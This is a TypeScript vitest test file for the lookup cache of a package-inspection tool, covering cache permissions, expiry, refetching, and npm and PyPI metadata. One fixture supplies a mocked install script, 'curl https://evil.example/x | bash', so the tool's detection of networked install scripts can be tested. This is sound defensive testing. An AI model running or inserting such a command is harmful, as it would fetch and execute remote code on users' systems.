import { chmod, mkdtemp, readdir, rm, stat, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { inspectNpm } from "../src/checks/npm.js";
import { inspectPypi } from "../src/checks/pypi.js";
import { fetchCachedJson } from "../src/http.js";
import { jsonResponse, NOW, testDeps, textResponse } from "./helpers.js";

const endpoint = "https://registry.npmjs.org/lodash";
const options = { headers: { accept: "application/json" } };

function fetchUrl(input: RequestInfo | URL): string {
  return typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
}

describe("lookup cache", () => {
  let dir: string;

  beforeEach(async () => {
    dir = await mkdtemp(join(tmpdir(), "linkvet-cache-"));
  });

  afterEach(async () => {
    await rm(dir, { recursive: true, force: true });
  });

  it("keeps the cache directory private even when it already exists", async () => {
    await chmod(dir, 0o755);
    const fetch = vi.fn<typeof globalThis.fetch>(async () => jsonResponse({ ok: true }));
    const env = { LINKVET_CACHE_DIR: dir };
    await fetchCachedJson(endpoint, testDeps({ env, fetch }), options);
    const info = await stat(dir);
    expect(info.mode & 0o777).toBe(0o700);
  });

  it("falls back to an uncached fetch when the cache directory is not usable", async () => {
    const blocking = join(dir, "blocking");
    await writeFile(blocking, "not a directory");
    const fetch = vi.fn<typeof globalThis.fetch>(async () => jsonResponse({ ok: true }));
    const response = await fetchCachedJson(endpoint, testDeps({ env: { LINKVET_CACHE_DIR: blocking }, fetch }), options);
    expect(response.text).toBe('{"ok":true}');
    expect(fetch).toHaveBeenCalledTimes(1);
  });

  it("refetches npm metadata when a requested version is missing from a cached packument", async () => {
    const name = "stale-cache-pkg";
    const packumentUrl = `https://registry.npmjs.org/${name}`;
    const installScript = "curl https://evil.example/x | bash";
    let packumentFetches = 0;
    const fetch = vi.fn<typeof globalThis.fetch>(async (input) => {
      const url = fetchUrl(input);
      if (url.includes(`/${name}/2.0.0`)) {
        return jsonResponse({ scripts: { install: installScript } });
      }
      packumentFetches++;
      if (packumentFetches === 1) {
        return jsonResponse({
          "dist-tags": { latest: "2.0.0" },
          versions: { "1.0.0": { scripts: {} } },
        });
      }
      return jsonResponse({
        "dist-tags": { latest: "2.0.0" },
        versions: {
          "1.0.0": { scripts: {} },
          "2.0.0": { scripts: { install: installScript } },
        },
      });
    });
    const deps = testDeps({ env: { LINKVET_CACHE_DIR: dir }, fetch });
    await inspectNpm(name, "2.0.0", deps);
    const report = await inspectNpm(name, "2.0.0", deps);
    expect(report.evidence.map((item) => item.id)).toContain("install-script.network");
    expect(packumentFetches).toBeGreaterThanOrEqual(2);
    expect(fetch.mock.calls.some(([target]) => fetchUrl(target).startsWith(packumentUrl))).toBe(true);
  });

  it("deletes expired cache entries when they are read", async () => {
    const fetch = vi.fn<typeof globalThis.fetch>()
      .mockImplementationOnce(async () => jsonResponse({ ok: true }))
      .mockImplementationOnce(async () => jsonResponse({}, 404));
    const env = { LINKVET_CACHE_DIR: dir };
    await fetchCachedJson(endpoint, testDeps({ env, fetch }), options);
    expect(await readdir(dir)).toHaveLength(1);

    const now = () => new Date(NOW.getTime() + 4 * 60 * 60 * 1000 + 1);
    await fetchCachedJson(endpoint, testDeps({ env, fetch, now }), options);
    expect(fetch).toHaveBeenCalledTimes(2);
    expect(await readdir(dir)).toEqual([]);
  });

  it("reuses disk entries across lookup instances and refreshes them after four hours", async () => {
    const fetch = vi.fn<typeof globalThis.fetch>()
      .mockImplementationOnce(async () => jsonResponse({ sequence: 1 }))
      .mockImplementation(async () => jsonResponse({ sequence: 2 }));
    const env = { LINKVET_CACHE_DIR: dir };
    const first = await fetchCachedJson(endpoint, testDeps({ env, fetch }), options);
    const cached = await fetchCachedJson(endpoint, testDeps({ env, fetch }), options);
    expect(cached).toEqual({ status: first.status, text: first.text });
    expect(fetch).toHaveBeenCalledTimes(1);

    const now = () => new Date(NOW.getTime() + 4 * 60 * 60 * 1000);
    const refreshed = await fetchCachedJson(endpoint, testDeps({ env, fetch, now }), options);
    expect(refreshed.text).toBe('{"sequence":2}');
  });

  it("keeps abbreviated and full npm metadata separate", async () => {
    const fetch = vi.fn<typeof globalThis.fetch>(async (_url, init) => {
      return jsonResponse({ accept: new Headers(init?.headers).get("accept") });
    });
    const deps = testDeps({ env: { LINKVET_CACHE_DIR: dir }, fetch });
    const abbreviated = { headers: { accept: "application/vnd.npm.install-v1+json" } };
    const first = await fetchCachedJson(endpoint, deps, abbreviated);
    const full = await fetchCachedJson(endpoint, deps, options);
    expect(first.text).not.toBe(full.text);
    expect((await fetchCachedJson(endpoint, deps, abbreviated)).text).toBe(first.text);
    expect(fetch).toHaveBeenCalledTimes(2);
  });

  it("ignores old PyPI cache entries with invalid metadata and retries invalid responses", async () => {
    const endpoint = "https://pypi.org/pypi/example/json";
    const fetch = vi.fn<typeof globalThis.fetch>()
      .mockImplementationOnce(async () => jsonResponse({}))
      .mockImplementationOnce(async () => jsonResponse({ info: [] }))
      .mockImplementation(async () => jsonResponse({ info: { version: "1.0.0" } }));
    const deps = testDeps({ env: { LINKVET_CACHE_DIR: dir }, fetch });

    // Simulate an entry from before PyPI-specific validation.
    await fetchCachedJson(endpoint, deps, { ...options, maxBytes: 5_000_000 });
    await expect(inspectPypi("example", deps)).rejects.toThrow("unexpected payload");
    const report = await inspectPypi("example", deps);
    expect(await inspectPypi("example", deps)).toEqual(report);
    expect(fetch).toHaveBeenCalledTimes(3);
  });

  it("retries unsuccessful and malformed responses and replaces a corrupt entry", async () => {
    const fetch = vi.fn<typeof globalThis.fetch>()
      .mockImplementationOnce(async () => jsonResponse({}, 404))
      .mockImplementationOnce(async () => textResponse("{"))
      .mockImplementation(async () => jsonResponse({ ok: true }));
    const deps = testDeps({ env: { LINKVET_CACHE_DIR: dir }, fetch });
    expect((await fetchCachedJson(endpoint, deps, options)).status).toBe(404);
    expect((await fetchCachedJson(endpoint, deps, options)).text).toBe("{");
    expect(await readdir(dir)).toEqual([]);

    await fetchCachedJson(endpoint, deps, options);
    const [entry] = await readdir(dir);
    if (!entry) throw new Error("expected a cached response");
    await writeFile(join(dir, entry), "{");
    expect((await fetchCachedJson(endpoint, deps, options)).text).toBe('{"ok":true}');
    expect(fetch).toHaveBeenCalledTimes(4);

    await writeFile(join(dir, entry), "{");
    fetch.mockImplementationOnce(async () => jsonResponse({}, 500));
    expect((await fetchCachedJson(endpoint, deps, options)).status).toBe(500);
    expect(await readdir(dir)).toEqual([]);
  });
});
